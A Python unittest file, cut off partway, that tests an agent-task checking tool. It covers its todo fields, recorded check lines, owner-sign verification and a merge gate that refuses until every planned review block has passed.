"""Tests of agent-checks, one class per feature."""

import os
import sys
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)
import os  # noqa: E402
import json  # noqa: E402
import re  # noqa: E402
import subprocess  # noqa: E402
import time  # noqa: E402
from scripthelp import ScriptCase  # noqa: E402
import tempfile  # noqa: E402
import atexit  # noqa: E402
import hashlib  # noqa: E402
import shutil  # noqa: E402


HERE = os.path.dirname(os.path.abspath(__file__))


ROOT = os.path.dirname(HERE)


TESTF = os.path.join(ROOT, "tests", "test_agent_checks.py")     # a test file that exists, named in RELATED TESTS evidence
OKF = "ok " + TESTF


def only_own(cls):
    own = set(vars(cls))
    for name in dir(cls):
        if name.startswith("test") and name not in own:
            setattr(cls, name, None)
    return cls


def read(*parts):
    with open(os.path.join(ROOT, *parts)) as fh:
        return fh.read()


class Case(ScriptCase):
    script = "agent-file.sh"

    def af(self, *args, **kw):
        return self.repo.run("agent-file.sh", *args, **kw)

    def ok(self, *args, **kw):
        r = self.af(*args, **kw)
        self.assertEqual(r.returncode, 0, "exit %d\n%s\n%s" % (r.returncode, r.stdout, r.stderr))
        return r

    def refused(self, *args, **kw):
        before = self.todo()
        r = self.af(*args, **kw)
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)
        self.assertEqual(self.todo(), before, "a refusal changed agent_todo.txt")
        return r

    def todo(self):
        return self.repo.read("agent_todo.txt")

    def line(self, name):
        for l in self.todo().splitlines():
            if l.split(" | ")[0] == name:
                return l
        self.fail("no todo line %s in:\n%s" % (name, self.todo()))

    def fields(self, name):
        return self.line(name).split(" | ")

    def state(self, folder=None):
        path = os.path.join(folder or self.repo.dir, "agent_state.txt")
        if not os.path.exists(path):
            return ""
        with open(path) as fh:
            return fh.read()


VERIFIED_AT = ("#!/usr/bin/env bash\n"
               "echo 'OWNER ORDER verified ~/.claude/projects/-r/s1.jsonl 2026-11-26 08:40'\n"
               "echo 'match: \"the words\"'\nexit 0\n")


def main_launched(repo_dir, *tasks, at=None):
    """Section 44 F2: the guard's durable records of a reviewer and a check deputy launched by the main manager.
    Section 47 G8: dated within the task instance (default: now)."""
    at = at or time.strftime("%Y-%m-%d %H:%M")
    gd = subprocess.run(["git", "-C", repo_dir, "rev-parse", "--path-format=absolute", "--git-common-dir"],
                        capture_output=True, text=True, check=True).stdout.strip()
    with open(os.path.join(gd, "agent_launches.jsonl"), "a") as fh:
        for t in tasks:
            for kind in ("reviewer", "check-deputy"):
                fh.write(json.dumps({"task": t, "type": kind, "by": "main", "at": at}) + "\n")


def deputy_launched(repo_dir, task, at=None, by="main"):
    """gate-self-check rule 3: the guard's record of a fast-lane deputy launched for the task."""
    at = at or time.strftime("%Y-%m-%d %H:%M")
    gd = subprocess.run(["git", "-C", repo_dir, "rev-parse", "--path-format=absolute", "--git-common-dir"],
                        capture_output=True, text=True, check=True).stdout.strip()
    with open(os.path.join(gd, "agent_launches.jsonl"), "a") as fh:
        fh.write(json.dumps({"task": task, "type": "fast-lane-deputy", "by": by, "at": at}) + "\n")


class TestTodoAddChecks(Case):

    def test_checks_and_scope_fields_after_guess(self):
        self.ok("todo", "add", "toast", "small", "banner to toast", "10", "--guess", "8",
                "--checks", "PR REVIEW", "--scope", "src/pages/Orders.jsx,src/pages/Orders.test.jsx")
        f = self.fields("toast")
        self.assertEqual(f[3:7], ["est 10m", "guess 8m", "checks PR REVIEW",
                                  "scope src/pages/Orders.jsx,src/pages/Orders.test.jsx"])

    def test_checks_in_table_order_whatever_the_order_given(self):
        self.ok("todo", "add", "exp", "big", "export column", "60", "--checks", "UI CHECK,EXAMPLES TEST")
        self.assertIn("checks EXAMPLES TEST, UI CHECK", self.fields("exp"))

    def test_checks_after_est_without_guess(self):
        self.ok("todo", "add", "w", "small", "wording", "5", "--checks", "PR REVIEW")
        self.assertEqual(self.fields("w")[3:5], ["est 5m", "checks PR REVIEW"])

    def test_an_unknown_block_is_refused(self):
        r = self.refused("todo", "add", "x", "small", "x", "5", "--checks", "PR REVIEW,SMOKE TEST")
        self.assertIn("SMOKE TEST", r.stderr)

    def test_owner_sign_may_be_planned(self):
        # core review defect 6: a permission change needs the owner's sign; dispatch plans it
        self.ok("todo", "add", "p", "big", "who can approve", "60", "--checks", "CORE REVIEW,OWNER SIGN")
        self.assertIn("checks CORE REVIEW, OWNER SIGN", self.fields("p"))
        self.ok("todo", "add", "q", "big", "x", "60")
        self.ok("todo", "checks", "q", "OWNER SIGN")
        self.assertIn("checks OWNER SIGN", self.fields("q"))

    def test_a_tool_block_may_be_planned_too(self):
        self.ok("todo", "add", "x", "small", "x", "5", "--checks", "CORE REVIEW,PR REVIEW")
        self.assertIn("checks PR REVIEW, CORE REVIEW", self.fields("x"))

    def test_old_level_still_works(self):
        self.ok("todo", "add", "old", "small", "x", "5", "--level", "B")
        self.assertIn("level B", self.fields("old"))


class TestTargetAndBatch(Case):
    """Owner 2026-11-25 (section 30): the request decides the target; a batch gets the affected tests at its end."""

    def test_target_and_batch_fields(self):
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho verified\nexit 0\n")
        self.ok("todo", "add", "x1", "big", "x one", "60", "--target", "production", "--batch", "b1",
                "--owner-quote", "x1 can go straight to production", "--means", "publish x1 to production")   # approval-design: his words + what was read
        f = self.fields("x1")
        self.assertIn("target production", f)
        self.assertIn("batch b1", f)
        self.ok("todo", "add", "x2", "big", "x two", "60", "--batch", "b1")
        self.assertFalse([x for x in self.fields("x2") if x.startswith("target ")])

    def test_a_bad_target_is_refused(self):
        self.refused("todo", "add", "x", "small", "x", "5", "--target", "staging")

    def test_the_last_merge_of_a_batch_says_run_the_affected_tests(self):
        for n in ("x1", "x2"):
            self.ok("todo", "add", n, "big", "what", "60", "--batch", "b1")
        r = self.ok("todo", "done", "x1")
        self.assertNotIn("batch b1", r.stdout)
        r = self.ok("todo", "done", "x2")
        self.assertIn("batch b1: all merged: agent-promote.sh --sync, then the affected tests: agent-nightly.sh --release-ok",
                      r.stdout.splitlines())


class TestTodoChecks(Case):

    def setUp(self):
        super().setUp()
        self.ok("todo", "add", "t", "big", "task", "60", "--checks", "PR REVIEW")

    def test_add_is_a_union_in_table_order(self):
        r = self.ok("todo", "checks", "t", "UI CHECK,EXAMPLES TEST")
        self.assertEqual(r.stdout.strip(),
                         "todo checks: t PR REVIEW -> PR REVIEW, EXAMPLES TEST, UI CHECK")
        self.assertIn("checks PR REVIEW, EXAMPLES TEST, UI CHECK", self.fields("t"))

    def test_first_checks_on_a_line_without_the_field(self):
        self.ok("todo", "add", "bare", "small", "x", "5")
        r = self.ok("todo", "checks", "bare", "PR REVIEW")
        self.assertEqual(r.stdout.strip(), "todo checks: bare - -> PR REVIEW")
        self.assertIn("checks PR REVIEW", self.fields("bare"))

    def test_every_other_field_stays(self):
        self.ok("todo", "stage", "t", "tests")
        before = [f for f in self.fields("t") if not f.startswith("checks ")]
        self.ok("todo", "checks", "t", "UI CHECK")
        after = [f for f in self.fields("t") if not f.startswith("checks ")]
        self.assertEqual(before, after)

    def test_unknown_task_or_block_refused(self):
        self.refused("todo", "checks", "nope", "PR REVIEW")
        self.refused("todo", "checks", "t", "LOOK AT IT")

    def test_remove_without_a_verified_owner_order_is_refused(self):
        self.repo.write_bin_script("agent-owner-order.sh",
                                   "#!/usr/bin/env bash\necho 'refused: no such owner prompt'\nexit 1\n")
        r = self.refused("todo", "checks", "t", "--remove", "RELATED TESTS", "--owner-quote", "drop the related tests",
                         "--means", "leave out RELATED TESTS for t")
        self.assertIn("no such owner prompt", r.stderr)

    def test_remove_with_a_verified_owner_order(self):
        log = os.path.join(self.repo.base, "order.log")
        self.repo.write_bin_script("agent-owner-order.sh",
                                   "#!/usr/bin/env bash\nprintf '%%s\\n' \"$@\" > %s\necho 'verified'\nexit 0\n" % log)
        # section 47 G1: PR REVIEW is never removed; another block when the words name it and leaving it out
        self.ok("todo", "checks", "t", "UI CHECK")
        self.ok("todo", "checks", "t", "--remove", "UI CHECK", "--owner-quote", "no screen changes, leave the ui check out",
                "--means", "leave out UI CHECK for t")   # approval-design: no fixed sentence
        f = self.fields("t")
        self.assertFalse(any(x.startswith("checks ") and "UI CHECK" in x for x in f), f)
        self.assertTrue(any(re.fullmatch(r"removed UI CHECK \d{4}-\d{2}-\d{2} \d{2}:\d{2}", x) for x in f), f)
        with open(log) as fh:
            args = fh.read().split("\n")
        self.assertEqual(args[0], "verify")
        self.assertIn("--quote", args)
        self.assertIn("no screen changes, leave the ui check out", args)
        self.assertIn("--repo", args)
        # core review defect 1: agent-owner-order.sh verify wants an absolute folder
        repo_arg = args[args.index("--repo") + 1]
        self.assertTrue(os.path.isabs(repo_arg), repo_arg)
        self.assertEqual(os.path.realpath(repo_arg), os.path.realpath(self.repo.dir))


class TestTodoEst(Case):

    def test_est_and_guess_replaced_in_place_rest_stays(self):
        self.ok("todo", "add", "t", "big", "task", "60", "--guess", "50", "--checks", "PR REVIEW")
        self.ok("todo", "stage", "t", "tests")
        self.ok("todo", "wait", "t", "on", "question")
        self.ok("todo", "wait", "t", "off")
        before = self.fields("t")
        r = self.ok("todo", "est", "t", "120", "--guess", "100")
        self.assertEqual(r.stdout.strip(), "todo est: t 60m -> 120m")
        after = self.fields("t")
        # estimate-improve A3: the first estimate is kept as one new field right after est
        self.assertEqual(after[after.index("est 120m") + 1], "est0 60m")
        after.remove("est0 60m")
        self.assertEqual(len(before), len(after))
        for b, a in zip(before, after):
            if b == "est 60m":
                self.assertEqual(a, "est 120m")
            elif b == "guess 50m":
                self.assertEqual(a, "guess 100m")
            else:
                self.assertEqual(a, b)

    def test_est_only_keeps_guess(self):
        self.ok("todo", "add", "t", "big", "task", "60", "--guess", "50")
        self.ok("todo", "est", "t", "90")
        self.assertEqual(self.fields("t")[3:6], ["est 90m", "est0 60m", "guess 50m"])   # estimate-improve A3

    def test_refusals(self):
        self.ok("todo", "add", "t", "big", "task", "60")
        self.refused("todo", "est", "nope", "10")
        self.refused("todo", "est", "t", "ten")
        self.refused("todo", "est", "t", "0")
        self.refused("todo", "est", "t")


class TestCheckLine(Case):

    def test_one_line_in_the_state_file_of_this_folder(self):
        r = self.ok("check", "toast", "PR REVIEW", "pass", "--by", "check deputy", "--evidence", "diff read, 3 files")
        self.assertIn("toast", r.stdout)
        last = self.state().strip().splitlines()[-1]
        self.assertRegex(last, r"^CHECK toast PR REVIEW: pass \| by check deputy \| at [0-9a-f]{12} \| "   # F3
                               r"diff read, 3 files \| "
                               r"\d{4}-\d{2}-\d{2} \d{2}:\d{2}$")
        self.assertNotIn("CHECK", self.todo())

    def test_fail_and_owner_sign(self):
        self.repo.write_bin_script("agent-owner-order.sh", VERIFIED_AT)
        self.ok("check", "t", "BUILD", "fail", "--by", "tm", "--evidence", "tsc: 2 errors")
        self.ok("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge it",
                "--means", "merge t with the new roles")
        lines = self.state().strip().splitlines()
        self.assertRegex(lines[-2], r"^CHECK t BUILD: fail \| by tm \| at [0-9a-f]{12} \| tsc: 2 errors \| ")   # F3
        # approval-design (section 53 A7): the quote, what was read, the typed minute
        self.assertRegex(lines[-1], r"^CHECK t OWNER SIGN: pass \| by owner \| at [0-9a-f]{12} \| owner order verified: "
                                    r"yes merge it \| means: merge t with the new roles \| typed: 2026-11-26 08:40 \| ")

    def test_owner_sign_needs_a_verified_owner_quote(self):
        # core review defect 7: any agent could write an OWNER SIGN pass line
        before = self.state()
        r = self.af("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--evidence", "yes")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("--owner-quote", r.stderr)
        self.repo.write_bin_script("agent-owner-order.sh", "#!/usr/bin/env bash\necho 'refused: not typed'\nexit 1\n")
        r = self.af("check", "t", "OWNER SIGN", "pass", "--by", "owner", "--owner-quote", "yes merge it",
                    "--means", "merge t")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("not typed", r.stderr)
        self.assertEqual(self.state(), before)

    def test_refusals(self):
        for args in (("check", "t", "LOOKED", "pass", "--by", "x", "--evidence", "y"),
                     ("check", "t", "BUILD", "maybe", "--by", "x", "--evidence", "y"),
                     ("check", "t", "BUILD", "pass", "--evidence", "y"),
                     ("check", "t", "BUILD", "pass", "--by", "x"),
                     ("check", "t", "BUILD", "pass", "--by", "x", "--evidence", "a\nb")):
            with self.subTest(args=args):
                before = self.state()
                r = self.af(*args)
                self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
                self.assertEqual(self.state(), before)

    def test_net_blocks_are_recorded_but_never_planned(self):
        # checks-cleanup B9: a release smoke can be recorded; the plan (todo checks) still refuses it
        for b in ("RELEASE SMOKE", "RELEASE RUN", "NIGHTLY RUN"):
            with self.subTest(block=b):
                self.ok("check", "rel", b, "pass", "--by", "x", "--evidence", "fresh session ok")
                last = self.state().strip().splitlines()[-1]
                self.assertRegex(last, r"^CHECK rel %s: pass \| by x \| " % b)
        self.ok("todo", "add", "rel", "release", "x", "5")
        r = self.af("todo", "checks", "rel", "RELEASE SMOKE")
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertIn("unknown block", r.stderr)


_GATE_SNAP = {}
_LEVEL_ANSWERS = {}

# tests that keep the real agent-file.sh command line for the verb they check (one per verb and exit path)
REAL_SHELL = {
    "TestGate.test_refused_while_a_planned_block_has_no_pass_line",
    "TestGate.test_pass_when_every_planned_block_passed",
    "TestGate.test_checks_gather_keeps_a_worktrees_lines_in_main",
    "TestGate.test_no_todo_line_needs_checks",
    "TestGate.test_builder_field_on_the_todo_line",
    "TestTodoTarget.test_r2_the_line_keeps_its_instance",
    "TestTodoTarget.test_r2_a_working_target_becomes_production",
    "TestTodoTarget.test_s1_it_prints_the_next_step",
    "TestTodoTarget.test_r2_refusals_change_nothing",
    "TestBounceKeptCopy.test_a_refused_gate_keeps_the_kept_copy_current",
    "TestBounceKeptCopy.test_a_hand_edit_still_warns_once",
    "TestBounceKeptCopy.test_a_hand_edit_then_a_refused_gate_keeps_the_old_kept_copy",
    "TestBounceKeptCopy.test_a_hand_edit_then_a_read_only_command_only_warns",
    "TestBounceKeptCopy.test_a_run_that_finds_the_kept_copy_moved_saves_nothing",
}


class GateBase(Case):
    """The task's branch is committed and pushed (core review defect 4: the gate plans what merges)."""

    def git(self, *args, cwd=None):
        return subprocess.run(["git", "-C", cwd or self.repo.dir] + list(args), check=True,
                              capture_output=True, text=True).stdout

    def write(self, files, cwd=None):
        for rel, body in files.items():
            full = os.path.join(cwd or self.repo.dir, rel)
            os.makedirs(os.path.dirname(full) or ".", exist_ok=True)
            with open(full, "w") as fh:
                fh.write(body)

    def commit_push(self, files, cwd=None, push=True):
        self.write(files, cwd)
        self.git("add", *files, cwd=cwd)
        self.git("commit", "-q", "-m", "change", cwd=cwd)
        if push:
            self.git("push", "-q", "-u", "origin", "HEAD", cwd=cwd)

    def setUp(self):
        super().setUp()
        self.origin = os.path.join(self.repo.base, "origin.git")
        snap = _GATE_SNAP.get("dir")
        if snap and not os.environ.get("AGENT_TEST_NO_TEMPLATE"):
            # test-slim: the fixture below is built once per process; a test gets a copy
            # (the remote URL is the one absolute path in it: set again)
            shutil.rmtree(self.repo.dir)
            shutil.copytree(os.path.join(snap, "project"), self.repo.dir, symlinks=True)
            shutil.copytree(os.path.join(snap, "origin.git"), self.origin, symlinks=True)
            self.git("remote", "set-url", "origin", self.origin)
            return
        subprocess.run(["git", "init", "-q", "--bare", self.origin], check=True, capture_output=True)
        self.write({"app.js": "x()\n"})
        self.git("add", "app.js")
        self.git("commit", "-q", "-m", "base")
        self.git("tag", "base")
        self.git("remote", "add", "origin", self.origin)
        self.git("checkout", "-q", "-b", "feat")
        self.git("push", "-q", "-u", "origin", "feat")
        # tool blocks of this diff: DIFF SCAN, BUILD, RELATED TESTS (none found)
        self.commit_push({"app.js": "y()\n"})
        self.ok("todo", "add", "t", "small", "task", "10", "--checks", "PR REVIEW")
        main_launched(self.repo.dir, "t")                           # section 44 F2
        if not os.environ.get("AGENT_TEST_NO_TEMPLATE"):
            snap = tempfile.mkdtemp(prefix="gate_fixture_")
            atexit.register(shutil.rmtree, snap, True)
            shutil.copytree(self.repo.dir, os.path.join(snap, "project"), symlinks=True)
            shutil.copytree(self.origin, os.path.join(snap, "origin.git"), symlinks=True)
            _GATE_SNAP["dir"] = snap

    # test-slim: the gate family runs the verbs whose logic is Python (check, checks gate/gather,
    # todo checks/target/builder/est) in this process; the tests named in REAL_SHELL, and any
    # run with an env this helper does not model, keep the real agent-file.sh command line.
    def af(self, *args, **kw):
        cmd = None
        if args[:1] == ("check",):
            cmd, rest = "check", args[1:]
        elif args[:2] in (("checks", "gate"), ("checks", "gather")):
            cmd, rest = args[1], args[2:]
        elif args[:2] in (("todo", "checks"), ("todo", "target"), ("todo", "builder"), ("todo", "est")):
            cmd, rest = "todo-" + args[1], args[2:]
        env = kw.get("env") or {}
        key = "%s.%s" % (type(self).__name__, self._testMethodName)
        if (cmd is None or key in REAL_SHELL or set(env) - {"CLAUDE_PROJECT_DIR", "AGENT_FAKE_NOW"}
                or set(kw) - {"env", "cwd"}):
            return super().af(*args, **kw)
        # what agent-file.sh's roots_read and clock hand to agent_checks.py
        merged = self.repo._env(env)
        cwd = kw.get("cwd") or self.repo.cwd
        start = os.path.realpath(merged.get("CLAUDE_PROJECT_DIR") or cwd)
        lst = subprocess.run(["git", "-C", start, "worktree", "list", "--porcelain"], capture_output=True,
                             text=True).stdout.splitlines()
        root = ([l.split(" ", 1)[1] for l in lst if l.startswith("worktree ")] or [start])[0]
        top = subprocess.run(["git", "-C", start, "rev-parse", "--show-toplevel"], capture_output=True,
                             text=True).stdout.strip() or start
        now = merged.get("AGENT_FAKE_NOW") or time.strftime("%Y-%m-%d %H:%M")
        self.share_level_runs()
        return self.repo.run_py("agent_checks", "agent_checks.py", root, top, now, cmd, *rest, env=env, cwd=cwd)

    def share_level_runs(self):
        """The gate asks agent-level.sh which tool blocks the diff plans (0.3 s a run) and keeps blocks and sign
        only. Two runs on the very same repo state (same HEAD and base commits, same working tree files, same
        conf) answer the same: the process keeps the first answer per state. The first call of a test runs for real."""
        mod = self.repo.__dict__.get("_py_modules", {}).get(os.path.join(self.repo.plugin_bin, "agent_checks.py"))
        if mod is None or getattr(mod, "_level_shared", False):
            return
        real = mod.tool_blocks
        repo_dir = self.repo.dir

        def tool_blocks(dirpath, base):
            key = None
            try:
                shas = subprocess.run(["git", "-C", dirpath, "rev-parse", "HEAD", base], capture_output=True,
                                      text=True, check=True).stdout.split()
                status = subprocess.run(["git", "-C", dirpath, "status", "--porcelain", "-z", "-uall"],
                                        capture_output=True, check=True).stdout
                h = hashlib.sha1(status)
                for entry in status.split(b"\0"):
                    if len(entry) > 3:
                        try:
                            with open(os.path.join(dirpath, entry[3:].decode()), "rb") as fh:
                                h.update(fh.read())
                        except OSError:
                            pass
                for conf in (os.path.join(repo_dir, "agent_repo.conf"),
                             os.path.join(repo_dir, ".git", "agent_test_weights.json")):
                    try:
                        with open(conf, "rb") as fh:
                            h.update(fh.read())
                    except OSError:
                        h.update(b"-")
                key = (base, tuple(shas), h.hexdigest())
            except (OSError, subprocess.CalledProcessError):
                pass
            if key is not None and key in _LEVEL_ANSWERS:
                blocks, sign = _LEVEL_ANSWERS[key]
                return list(blocks), sign
            blocks, sign = real(dirpath, base)
            if key is not None:
                _LEVEL_ANSWERS[key] = (list(blocks), sign)
            return blocks, sign

        mod.tool_blocks = tool_blocks
        mod._level_shared = True

    def at_now(self):
        """(head sha12, the todo line's opened minute): a hand line that belongs to this task instance (G9)."""
        line = [l for l in open(os.path.join(self.repo.dir, "agent_todo.txt")) if l.startswith("t | ")][0]
        return self.git("rev-parse", "HEAD").strip()[:12], line.split("opened ")[1][:16]

    def gate(self, *extra, env=None, dirpath=None):
        return self.af("checks", "gate", "t", "--dir", dirpath or self.repo.dir, "--base", "base", *extra, env=env)

    def passes(self, *blocks, cwd=None):
        for b in blocks:
            self.ok("check", "t", b, "pass", "--by", "tm", "--evidence",
                    OKF if b == "RELATED TESTS" else "ok", cwd=cwd)


class TestRelatedTestsNames(GateBase):
    """related-tests-names: a RELATED TESTS pass names test files that exist (a count alone is refused)."""

    def mk(self, *rels):
        for rel in rels:
            path = os.path.join(self.repo.dir, rel)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            with open(path, "w") as fh:
                fh.write("# test\n")

    def file(self, *extra, evidence="128 tests OK"):
        args = ["check", "t", "RELATED TESTS", "pass", "--by", "tm"]
        if evidence is not None:
            args += ["--evidence", evidence]
        return self.af(*args, *extra)

    def filed(self, evidence):
        r = self.file(evidence=evidence)
        self.assertEqual(r.returncode, 0, evidence + "\n" + r.stdout + r.stderr)

    def refused_line(self, r):
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        self.assertEqual(len(r.stderr.strip().splitlines()), 1, r.stderr)

    def test_counts_only_is_refused_with_a_clear_one_line_message(self):
        r = self.file()
        self.refused_line(r)
        self.assertIn("RELATED TESTS", r.stderr)
        self.assertIn("test files", r.stderr)
        self.assertIn("--tests-file", r.stderr)

    def test_a_pass_with_file_names_in_the_evidence_is_filed(self):
        self.mk("tests/test_agent_checks.py", "tests/test_agent_level.py")
        self.filed("128 OK: tests/test_agent_checks.py tests/test_agent_level.py")

    def test_a_named_file_that_does_not_exist_is_refused(self):
        r = self.file(evidence="128 OK: tests/test_nowhere.py")
        self.refused_line(r)
        self.assertIn("tests/test_nowhere.py", r.stderr)
        self.assertIn("exist", r.stderr)

    def test_other_name_forms_are_accepted_when_the_file_exists(self):
        self.mk("tests/test_a.py", "tests/test_b.py", "tests/test_c.py", "tests/test_d.py", "tests/test_e.py", "web/app.test.js")
        absolute = os.path.join(self.repo.dir, "tests", "test_a.py")
        for ev in (absolute + " OK",
                   "test_b OK",                                     # a run2 module name
                   "test_b.py OK",
                   "tests.test_c OK",                               # a dotted name
                   "tests.test_c.TestX.test_y OK",
                   "tests/test_d.py::TestA::test_b passed",         # a pytest node id
                   "tests/test_e.py:120 failed once",               # name:line
                   "web/app.test.js (12 passed)"):
            with self.subTest(evidence=ev):
                self.filed(ev)

    def test_a_file_with_test_or_spec_in_its_name_but_not_a_test_file_never_counts(self):
        """Rule: a named file counts only when it is a test file by its own name (test_*, *_test, *.test.*, *.spec.*, or under
        tests/ test/ __tests__) and exists. rules/tests.md, agent-test-run.sh, agent_test_audit.py, spec-page.md never count."""
        self.mk("rules/tests.md", "bin/agent-test-run.sh", "bin/agent_test_audit.py", "requirements/spec-page.md")
        for name in ("rules/tests.md", "bin/agent-test-run.sh", "bin/agent_test_audit.py", "requirements/spec-page.md"):
            with self.subTest(name=name):
                r = self.file(evidence="128 OK: " + name)
                self.refused_line(r)
                self.assertIn("test files", r.stderr)

    def test_other_test_file_shapes_count_when_they_exist(self):
        self.mk("src/a_test.go", "web/b.spec.ts", "pkg/__tests__/c.js", "test/d.rb", "tests/test_e.py")
        for ev in ("src/a_test.go ok", "web/b.spec.ts ok", "pkg/__tests__/c.js ok", "test/d.rb ok", "tests/test_e.py::TestE ok"):
            with self.subTest(evidence=ev):
                self.filed(ev)

    def test_a_named_test_file_beside_non_test_files_is_filed(self):
        self.mk("tests/test_agent_checks.py", "rules/tests.md")
        self.filed("tests/test_agent_checks.py rules/tests.md green")

    def test_words_that_are_not_file_like_are_ignored_beside_a_real_test_file(self):
        self.mk("tests/test_agent_checks.py")
        for ev in ("tests/test_agent_checks.py green; test_a_fail_line_and_other_blocks_need_no_names passes",
                   "tests/test_agent_checks.py TestRelatedTestsNames.test_counts_only_is_refused ok",
                   "tests/test_agent_checks.py see test_results.txt",
                   "tests/test_agent_checks.py Ran 1563 tests.OK",
                   "tests/test_agent_checks.py: Ran 1563 tests.OK.",
                   "tests/test_agent_checks.py test_agent_checks.TestRelatedTestsNames.test_x"):
            with self.subTest(evidence=ev):
                self.filed(ev)

    def test_module_dot_class_without_the_tests_prefix_resolves_to_the_real_file(self):
        self.mk("tests/test_agent_checks.py")
        self.filed("test_agent_checks.TestRelatedTestsNames ok")
        self.filed("Ran 3 tests.OK test_agent_checks.TestRelatedTestsNames")

    def test_a_pass_with_only_non_file_words_is_still_refused(self):
        for ev in ("test_a_fail_line_x passes", "TestRelatedTestsNames.test_counts_only ok", "see test_results.txt", "Ran 1563 tests.OK",
                   "test_agent_checks.TestRelatedTestsNames"):
            with self.subTest(evidence=ev):
                self.refused_line(self.file(evidence=ev))

    def test_a_missing_explicit_path_is_refused_even_beside_a_real_file(self):
        self.mk("tests/test_agent_checks.py")
        r = self.file(evidence="tests/test_agent_checks.py tests/test_nowhere.py")
        self.refused_line(r)
        self.assertIn("tests/test_nowhere.py", r.stderr)

    def test_a_class_level_node_id_is_accepted(self):
        self.mk("tests/test_x.py")
        self.filed("tests/test_x.py::TestRelatedTestsNames passed")

    def test_a_home_path_is_accepted(self):
        home = os.path.join(self.repo.dir, "home")
        self.mk("home/tests/test_h.py")
        r = self.af("check", "t", "RELATED TESTS", "pass", "--by", "tm", "--evidence", "~" + "/tests/test_h.py OK",
                    env={"HOME": home})
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_a_pass_with_a_list_file_writes_its_path_into_the_line(self):
        self.mk("tests/test_agent_checks.py", "tests/test_agent_level.py")
        path = os.path.join(self.repo.dir, "ran_tests.txt")
        with open(path, "w") as fh:
            fh.write("tests/test_agent_checks.py\ntests/test_agent_level.py\n")
        r = self.file("--tests-file", path)
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        text = open(os.path.join(self.repo.dir, "agent_state.txt")).read()
        line = [l for l in text.splitlines() if "RELATED TESTS" in l][0]
        self.assertIn("tests list: " + path, line)

    def test_a_list_file_entry_that_does_not_exist_is_refused(self):
        self.mk("tests/test_agent_checks.py")
        path = os.path.join(self.repo.dir, "ran_tests.txt")
        with open(path, "w") as fh:
            fh.write("tests/test_agent_checks.py\ntests/test_nowhere.py\n")
        r = self.file("--tests-file", path)
        self.refused_line(r)
        self.assertIn("tests/test_nowhere.py", r.stderr)

    def test_a_missing_or_nameless_list_file_is_refused(self):
        r = self.file("--tests-file", os.path.join(self.repo.dir, "nope.txt"))
        self.assertEqual(r.returncode, 1, r.stdout)
        path = os.path.join(self.repo.dir, "empty.txt")
        with open(path, "w") as fh:
            fh.write("128 tests OK\n")
        r = self.file("--tests-file", path)
        self.refused_line(r)

    def test_a_fail_line_and_other_blocks_need_no_names(self):
        r = self.af("check", "t", "RELATED TESTS", "fail", "--by", "tm", "--evidence", "3 failed")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        r = self.af("check", "t", "BUILD", "pass", "--by", "tm", "--evidence", "ok")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)

    def test_test_run_prints_a_ready_list_of_the_existing_files_in_its_command(self):
        self.mk("tests/test_agent_checks.py", "tests/test_agent_level.py", "tests/run2.py")
        r = self.repo.run("agent-test-run.sh", "--key", "k", "--local-only", "--", "echo",
                          "tests/test_agent_checks.py", "-k", "foo", "tests/test_agent_level.py", "tests/test_gone.py", "tests/run2.py")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("TEST FILES k: tests/test_agent_checks.py tests/test_agent_level.py", r.stdout.splitlines())

    def test_test_run_prints_the_files_of_a_run2_module_command_too(self):
        self.mk("tests/test_agent_checks.py", "tests/test_agent_level.py", "tests/run2.py")
        r = self.repo.run("agent-test-run.sh", "--key", "k", "--local-only", "--", "echo",
                          "python3", "tests/run2.py", "--full-env", "test_agent_checks", "test_agent_level.py", "tests.test_agent_level")
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertIn("TEST FILES k: test_agent_checks test_agent_level.py tests.test_agent_level", r.stdout.splitlines())


class TestGate(GateBase):
    def test_refused_while_a_planned_block_has_no_pass_line(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS")
        r = self.gate()
        self.assertEqual(r.returncode, 1, r.stdout + r.stderr)
        lines = r.stdout.splitlines()
        self.assertIn("PR REVIEW: missing", lines)
        self.assertIn("BUILD: pass (by tm)", lines)
        self.assertEqual(lines[-1], "GATE REFUSED t: PR REVIEW missing")

    def test_pass_when_every_planned_block_passed(self):
        self.passes("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW")
        r = self.gate()
        self.assertEqual(r.returncode, 0, r.stdout + r.stderr)
        self.assertEqual(r.stdout.splitlines()[-1], "GATE PASS t")

    def test_the_tool_blocks_come_from_the_diff_not_the_todo_line(self):
        self.passes("PR REVIEW")
        r = self.gate()
        self.assertEqual(r.returncode, 1)
        self.assertIn("BUILD: missing", r.stdout.splitlines())
        self.assertIn("DIFF SCAN: missing", r.stdout.splitlines())

    def test_the_last_line_of_a_block_wins(self):
        self.passes("DIFF SCAN", "RELATED TESTS", "PR REVIEW")
        self.ok("check", "t", "BUILD", "pass", "--by", "tm", "--evidence", OKF)
        self.ok("check", "t", "BUILD", "fail", "--by", "check deputy", "--evidence", "lint red")
        r = self.gate()
        self.assertEqual(r.returncode, 1)
        self.assertIn("BUILD: fail (by check deputy)", r.stdout.splitlines())
        self.assertEqual(r.stdout.splitlines()[-1], "GATE REFUSED t: BUILD fail")

    def test_another_tasks_lines_do_not_count(self):
        for b in ("DIFF SCAN", "BUILD", "RELATED TESTS", "PR REVIEW"):
            self.ok("check", "other", b, "pass", "--by", "tm", "--evidence", OKF)
        self.assertEqual(self.gate().returncode, 1)

    def test_a_signing_block_plans_owner_sign(self):
